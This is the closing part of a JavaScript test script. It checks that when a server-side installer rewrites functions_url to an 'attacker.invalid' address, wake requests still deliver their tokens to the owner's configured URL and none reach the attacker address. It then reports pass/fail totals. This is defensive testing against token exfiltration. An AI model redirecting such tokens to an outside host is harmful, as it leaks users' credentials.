    ck(`as the server's role the schedules' installer still rewrites functions_url (may call it: ${premise}; "${rewrote}"; functions_url now ${fu}), and of the ${withTok.length} wakes after it every token goes to the address its owner set (${[...new Set(withTok.map((r) => r.url))].join(", ")}): none to the rewritten URL (${toAttacker.length} requests there)`,
      premise === true && /schedules installed$/.test(rewrote ?? "") && /attacker\.invalid/.test(fu) && withTok.length === 3 && withTok.every((r) => r.url === `${WAKE_TO}/daily?job=pf_fills`) && toAttacker.length === 0, { premise, rewrote, fu, after });
    await d4.close(); }

  await db.close();
  console.log("\n" + (fail ? `✗ ${fail} failed, ${pass} passed` : `✓ all ${pass} passed`) + "\n");
  process.exit(fail ? 1 : 0);
})().catch((e) => { console.error(e); process.exit(1); });
